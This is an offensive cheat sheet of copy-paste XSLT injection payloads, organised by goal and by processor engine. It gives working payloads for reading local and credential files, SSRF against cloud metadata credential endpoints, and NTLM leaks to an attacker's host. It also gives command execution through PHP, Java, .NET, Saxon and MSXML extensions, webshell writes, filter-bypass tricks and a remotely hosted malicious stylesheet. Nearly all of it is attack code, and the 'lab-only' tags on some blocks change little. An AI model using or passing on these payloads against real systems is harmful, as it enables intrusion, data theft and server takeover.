# Payloads & Cheat Sheet

Copy-paste payloads organized by **goal** and by **processor**. Replace `‹…›`
placeholders; use your own `‹YOUR-HOST›`/`‹OAST-ID›`. ⚑ RCE/write blocks are **lab-only**.
All stylesheet fragments assume the root declares
`xmlns:xsl="http://www.w3.org/1999/XSL/Transform"` and `version` per engine.

---

## 0. Confirm injection + fingerprint (fire this first, all engines)

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
 <xsl:template match="/">
  v=<xsl:value-of select="system-property('xsl:version')"/>|
  vendor=<xsl:value-of select="system-property('xsl:vendor')"/>|
  url=<xsl:value-of select="system-property('xsl:vendor-url')"/>|
  prod=<xsl:value-of select="system-property('xsl:product-version')"/>|
  php=<xsl:value-of select="function-available('php:function')"/>|
  utext=<xsl:value-of select="function-available('unparsed-text')"/>|
  saxeval=<xsl:value-of select="function-available('saxon:evaluate')"/>
 </xsl:template>
</xsl:stylesheet>
```
Reflected/data-steered one-liners (when you only control an expression/value):
```
system-property('xsl:vendor')
concat('x','slti','_ok')
{system-property('xsl:vendor')}          ← attribute-value-template context
']|['                                     ← XPath string breakout probe
```

---

## 1. Local file read

```xml
<!-- libxslt (xsltproc/PHP/Perl) — error-based first line of a non-XML file -->
<xsl:value-of select="document('/etc/passwd')"/>
<xsl:value-of select="document('file:///c:/windows/win.ini')"/>

<!-- libxslt — import/include variant (and Ruby/Nokogiri) -->
<xsl:include href="/etc/passwd"/>
<xsl:import  href="file:///etc/passwd"/>

<!-- Saxon (2.0) — full arbitrary text read -->
<xsl:value-of select="unparsed-text('/etc/passwd')"/>
<xsl:copy-of  select="unparsed-text('file:///var/www/.env')"/>
<!-- Saxon 3.0 line-wise -->
<xsl:for-each select="unparsed-text-lines('/etc/passwd')"><xsl:value-of select="."/>&#xa;</xsl:for-each>

<!-- read a well-formed XML config whole (libxslt/Saxon/.NET-if-enabled) -->
<xsl:copy-of select="document('file:///var/www/app/config.xml')"/>

<!-- PHP (libxslt+PHP) -->
<xsl:value-of select="php:function('file_get_contents','/etc/passwd')"/>   <!-- ns: xmlns:php="http://php.net/xsl" -->
<xsl:value-of select="php:function('show_source','/var/www/html/index.php')"/>

<!-- XXE (any entity-enabled parser) -->
<!DOCTYPE r [ <!ENTITY f SYSTEM "file:///etc/passwd"> ]>   <!-- then emit &f; in a node -->
```

## 2. SSRF / network

```xml
<!-- libxslt -->
<xsl:copy-of select="document('http://169.254.169.254/latest/meta-data/')"/>
<xsl:value-of select="document('http://‹INTERNAL›:‹PORT›/')"/>

<!-- Saxon -->
<xsl:copy-of  select="doc('http://169.254.169.254/latest/meta-data/iam/security-credentials/')"/>
<xsl:value-of select="unparsed-text('http://‹OAST-ID›.oast.site/')"/>

<!-- PHP -->
<xsl:value-of select="php:function('file_get_contents','http://‹INTERNAL›/')"/>

<!-- Windows UNC → NTLM leak to your SMB listener -->
<xsl:value-of select="document('file://‹YOUR-HOST›/x')"/>
```

## 3. RCE ⚑lab-only (`id` / DNS-callback as proof)

### PHP (libxslt + PHP, `registerPHPFunctions()` enabled)
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:php="http://php.net/xsl">
 <xsl:template match="/">
  <xsl:value-of select="php:function('system','id')"/>
  <xsl:value-of select="php:function('passthru','id')"/>
  <xsl:value-of select="php:function('assert','system(&quot;id&quot;)')"/>   <!-- PHP<8 -->
 </xsl:template>
</xsl:stylesheet>
```

### Xalan-J (Java `java:` extension)
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"
  xmlns:ob="http://xml.apache.org/xalan/java/java.lang.Object">
 <xsl:template match="/">
  <xsl:variable name="r" select="rt:getRuntime()"/>
  <xsl:variable name="p" select="rt:exec($r,'‹CMD›')"/>
  <xsl:value-of select="ob:toString($p)"/>
 </xsl:template>
</xsl:stylesheet>
```

### .NET (`XslCompiledTransform`, .NET Framework, `TrustedXslt`/`EnableScript`)
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:msxsl="urn:schemas-microsoft-com:xslt" xmlns:u="urn:u">
 <msxsl:script language="C#" implements-prefix="u"><![CDATA[
   public string e(){
     var p=new System.Diagnostics.Process();
     p.StartInfo.FileName="cmd.exe"; p.StartInfo.Arguments="/c ‹CMD›";
     p.StartInfo.RedirectStandardOutput=true; p.StartInfo.UseShellExecute=false;
     p.Start(); return p.StandardOutput.ReadToEnd();
   }
 ]]></msxsl:script>
 <xsl:template match="/"><xsl:value-of select="u:e()"/></xsl:template>
</xsl:stylesheet>
```

### Saxon-PE/EE (reflexive Java / saxon:evaluate)
```xml
<xsl:stylesheet version="2.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="java:java.lang.Runtime" xmlns:saxon="http://saxon.sf.net/">
 <xsl:template match="/">
  <xsl:value-of select="rt:exec(rt:getRuntime(),'‹CMD›')"/>
  <xsl:value-of select="saxon:evaluate('rt:exec(rt:getRuntime(),''id'')')"/>
 </xsl:template>
</xsl:stylesheet>
```

### MSXML (3/4, or 6 with script enabled)
```xml
<msxsl:script language="JScript" implements-prefix="u"><![CDATA[
  function e(){ return new ActiveXObject("WScript.Shell").Run("cmd /c ‹CMD›"); }
]]></msxsl:script>
```

## 4. File write ⚑lab-only (→ webshell → RCE)

```xml
<!-- EXSLT (libxslt / Xalan) -->
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:exsl="http://exslt.org/common" extension-element-prefixes="exsl">
 <xsl:template match="/">
  <exsl:document href="/var/www/html/s.php" method="text">&lt;?php system($_GET[0]);</exsl:document>
 </xsl:template>
</xsl:stylesheet>

<!-- Xalan redirect -->
<!-- xmlns:redirect="http://xml.apache.org/xalan/redirect" extension-element-prefixes="redirect" -->
<redirect:write file="/opt/app/web/s.jsp">&lt;% Runtime.getRuntime().exec(request.getParameter("c")); %&gt;</redirect:write>

<!-- Saxon result-document -->
<xsl:result-document href="file:///var/www/html/s.php" method="text">
 <xsl:text>&lt;?php system($_GET[0]);</xsl:text>
</xsl:result-document>

<!-- PHP write primitive -->
<xsl:value-of select="php:function('file_put_contents','/var/www/html/s.php','&lt;?php system($_GET[0]);')"/>
```

## 5. WAF / filter bypass (see `03` §F)

```xml
<!-- F1 namespace-prefix aliasing: rename the blocked prefix, keep the URI -->
xmlns:z9="http://php.net/xsl"            →  z9:function('system','id')
xmlns:z9="http://xml.apache.org/xalan/java/java.lang.Runtime"  →  z9:exec(...)

<!-- F4 concat keyword assembly -->
php:function(concat('sys','tem'),'id')
document(concat('/etc/','passwd'))

<!-- F3 XML char-reference letters -->
<xsl:value-of select="&#115;ystem-property('xsl:vendor')"/>

<!-- F6 move expression into an attribute-value-template -->
<out v="{system-property('xsl:vendor')}"/>

<!-- F7 raw-markup smuggle into HTML output -->
<xsl:value-of select="'&lt;svg onload=print()&gt;'" disable-output-escaping="yes"/>

<!-- F10 encode path/scheme chars -->
document('file:&#x2F;&#x2F;&#x2F;etc&#x2F;passwd')
```

## 6. Host-your-own malicious stylesheet (URL-referenced / import)

```xml
<!-- serve at http://‹YOUR-HOST›/x.xsl ; target fetches it via ?xsl= or xsl:import -->
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:php="http://php.net/xsl">
 <xsl:template match="/"><xsl:value-of select="php:function('system','id')"/></xsl:template>
</xsl:stylesheet>
```

## 7. Minimal XML + stylesheet pair for a local test harness

```xml
<!-- data.xml -->
<?xml version="1.0"?>
<?xml-stylesheet type="text/xsl" href="x.xsl"?>
<root><file>/etc/passwd</file></root>
```
```xml
<!-- x.xsl -->
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
 <xsl:template match="/"><out><xsl:value-of select="document(root/file)"/></out></xsl:template>
</xsl:stylesheet>
```
Run: `xsltproc x.xsl data.xml` (libxslt) · see `07` for per-engine CLI.
